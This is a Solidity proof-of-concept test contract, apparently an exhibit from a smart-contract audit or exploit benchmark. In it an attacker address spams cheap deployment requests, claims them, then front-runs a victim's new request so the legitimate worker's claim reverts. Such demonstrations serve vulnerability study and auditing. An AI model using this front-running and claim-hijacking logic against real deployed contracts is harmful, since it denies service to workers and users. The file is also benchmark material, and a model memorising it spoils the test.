// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L07_r1 is ExhibitHarness {
    address internal constant LEGIT_WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant VICTIM = address(0xCAFE);

    function _createReq(address user, bytes32 pid, string memory prop, string memory url)
        internal
        returns (bytes32)
    {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);
    }

    function _claim(address worker, bytes32 pid, bytes32 rid) internal returns (bool ok) {
        vm.prank(worker);
        (ok,) = address(blueprint).call(
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, rid)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Before: a legitimate worker can claim a fresh victim request.
        bytes32 pid1 = keccak256("pid1");
        bytes32 rid1 = _createReq(VICTIM, pid1, "x", "y");
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, rid1)
        );
        assertTrue(okBefore, "legit claim before failed");

        // Attacker spams zero-cost minimal-payload requests and claims them.
        for (uint256 i = 0; i < 3; i++) {
            bytes32 pid = keccak256(abi.encode("spam", i));
            bytes32 rid = _createReq(ATTACKER, pid, "x", "y");
            bool ok = _claim(ATTACKER, pid, rid);
            assertTrue(ok, "attacker claim failed");
        }

        // After: victim creates a fresh request; attacker claims it first.
        bytes32 pid2 = keccak256("pid2");
        bytes32 rid2 = _createReq(VICTIM, pid2, "x", "y");
        bool okAttack = _claim(ATTACKER, pid2, rid2);
        assertTrue(okAttack, "attacker claim victim failed");

        // Legitimate worker can no longer claim the fresh request.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, rid2)
        );
        assertFalse(okAfter, "legit claim after should revert");
    }
}
